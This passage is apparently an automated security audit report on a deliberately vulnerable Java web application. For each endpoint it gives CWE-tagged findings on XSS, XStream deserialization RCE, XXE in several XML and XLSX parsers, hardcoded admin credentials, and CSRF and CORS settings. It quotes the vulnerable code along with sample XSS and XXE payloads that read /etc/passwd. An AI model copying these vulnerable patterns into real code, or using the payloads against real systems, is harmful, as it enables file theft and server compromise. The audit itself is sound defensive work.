- **Explanation**: The `/stored/store` endpoint takes the user-controlled `xss` parameter and stores it in a cookie without any validation or encoding. The `/stored/show` endpoint then retrieves this cookie value and returns it directly in the HTTP response body without sanitization. An attacker can first set a malicious payload (e.g., `<script>alert(1)</script>`) into the cookie via the store endpoint, then trick a victim into visiting `/stored/show`. The victim's browser will execute the stored script, leading to persistent XSS. This is especially dangerous because the payload persists in the cookie and can be triggered repeatedly.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The application deserializes attacker-controlled XML from the HTTP request body using XStream. The explicit call to `addPermission(AnyTypePermission.ANY)` disables all type restrictions, allowing deserialization of arbitrary classes. An attacker can craft a malicious XML payload (e.g., using `javax.script.ScriptEngineManager` or `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`) to achieve arbitrary code execution on the server. This is a well-known XStream RCE vector (e.g., CVE-2016-0792, CVE-2017-7957, and others). The comment even acknowledges that this setting affects all XStream versions. The impact is full remote code execution with the privileges of the application, leading to complete server compromise.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) Injection in multiple XML parsers
- **File**: `src/main/java/org/joychou/controller/XXE.java:48-60, 86-100, 123-139, 160-175, 198-211, 236-261, 286-309, 342-359, 388-399`
- **CWE**: CWE-611
- **Evidence**:
```java
// xmlReaderVuln (line 48-60)
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml

// SAXBuilderVuln (line 86-100)
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe

// SAXReaderVuln (line 123-139)
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe

// SAXParserVuln (line 160-175)
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());

// DigesterVuln (line 198-211)
Digester digester = new Digester();
digester.parse(new StringReader(body));

// DocumentBuilderVuln (line 236-261)
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);

// DocumentBuilderXincludeVuln (line 286-309)
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);
dbf.setNamespaceAware(true);
DocumentBuilder db = dbf.newDocumentBuilder();
Document document = db.parse(is);

// XMLReaderVuln (line 342-359)
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));

// DocumentHelperVuln (line 388-399)
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: Multiple endpoints accept user-supplied XML and parse it with default configurations that do not disable external entities or DTD processing. An attacker can submit a crafted XML payload containing an external entity (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) to read arbitrary local files, perform SSRF against internal services, or cause denial of service via entity expansion (billion laughs). The `DocumentBuilderVuln` endpoint even reflects parsed node content back to the user, enabling direct data exfiltration. The `DocumentBuilderXincludeVuln` additionally enables XInclude, allowing file inclusion via `<xi:include>`. All these endpoints lack the security features that are correctly applied in the corresponding `/sec` endpoints (e.g., `disallow-doctype-decl`, `external-general-entities=false`, `external-parameter-entities=false`).

### [MEDIUM] Reflected XSS via XML content in DocumentBuilderVuln response
- **File**: `src/main/java/org/joychou/controller/XXE.java:236-261`
- **CWE**: CWE-79
- **Evidence**:
```java
@RequestMapping(value = "/DocumentBuilder/vuln", method = RequestMethod.POST)
public String DocumentBuilderVuln(HttpServletRequest request) {
    ...
    Document document = db.parse(is);
    ...
    buf.append(String.format("%s: %s\n", node.getNodeName(), node.getTextContent()));
    ...
    return buf.toString();
}
```
- **Explanation**: The `DocumentBuilderVuln` endpoint parses user-supplied XML and returns the node names and text content directly in the HTTP response without any encoding or sanitization. If an attacker submits XML containing HTML/JavaScript in element text (e.g., `<foo><script>alert(1)</script></foo>`), the response will contain the unescaped script, which will execute in the victim's browser when the response is rendered. This is a classic reflected XSS vulnerability. The response content-type is not set to prevent HTML rendering, so browsers will interpret the returned text as HTML.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection via Apache POI XSSFWorkbook
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The application parses an uploaded XLSX file (which is a ZIP archive containing XML files) using Apache POI's `XSSFWorkbook` without disabling external entity resolution. If the POI version is vulnerable (3.10 or below for XXE, as noted in the code comments), an attacker can craft a malicious XLSX file containing an XML with an external entity that references local files (e.g., `file:///etc/passwd`) or internal network resources. When the workbook is parsed, the entity is resolved, and the file content is included in the cell values, which are then returned in the HTTP response. This allows an attacker to read arbitrary files from the server or perform SSRF attacks. The vulnerability is directly exploitable via the `/ooxml/readxlsx` endpoint by uploading a crafted file.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection in XLSX Streaming Reader
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The application passes an attacker-controlled `MultipartFile` directly to `StreamingReader.builder().open()`. The `xlsx-streamer` library (versions prior to 2.1.0) processes the `xl/workbook.xml` file inside the XLSX archive without disabling external entity resolution. An attacker can craft a malicious XLSX file containing an XXE payload in `xl/workbook.xml` (e.g., `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`). When the file is parsed, the library will resolve the external entity, allowing the attacker to read arbitrary local files (e.g., `/etc/passwd`, application secrets) or perform SSRF via `http://` URLs. The comment in the code confirms this is a known vulnerability and that the fix is to upgrade to version 2.1.0 or above. The application does not validate the file content or restrict entity resolution, making this directly exploitable by any unauthenticated user who can upload a file.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113-114`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application uses hardcoded usernames and passwords for authentication. An attacker who knows these credentials (which are publicly visible in the source code) can log in as any user, including the `admin` user with full `ADMIN` role privileges. This completely bypasses authentication and grants unauthorized access to all authenticated endpoints.

### [MEDIUM] CSRF protection can be disabled via configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-33, 53-55`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The CSRF protection is controlled by a configuration property that defaults to `false`. If the application is deployed with this default configuration (or if the property is not explicitly set to `true` in the production environment), CSRF protection is completely disabled. This allows attackers to perform state-changing requests (e.g., POST) on behalf of authenticated users without their consent, leading to CSRF attacks.

### [MEDIUM] CORS misconfiguration with credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97-102`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
allowOrigins.add("joychou.org");
...
configuration.setAllowedOrigins(allowOrigins);
configuration.setAllowCredentials(true);
```
- **Explanation**: The CORS configuration allows the origin `joychou.org` (without a scheme) and sets `allowCredentials(true)`. This means any website hosted on `joychou.org` (or a subdomain if DNS wildcard is used) can make authenticated cross-origin requests to the application. If an attacker can control content on `joychou.org` (e.g., through a subdomain takeover or XSS on that domain), they can steal user data or perform actions on behalf of authenticated users. Additionally, the origin `joychou.org` without a scheme is ambiguous and may be interpreted differently by browsers, potentially allowing unintended origins.

## src/main/resources/logback-online.xml

_No vulnerabilities found._
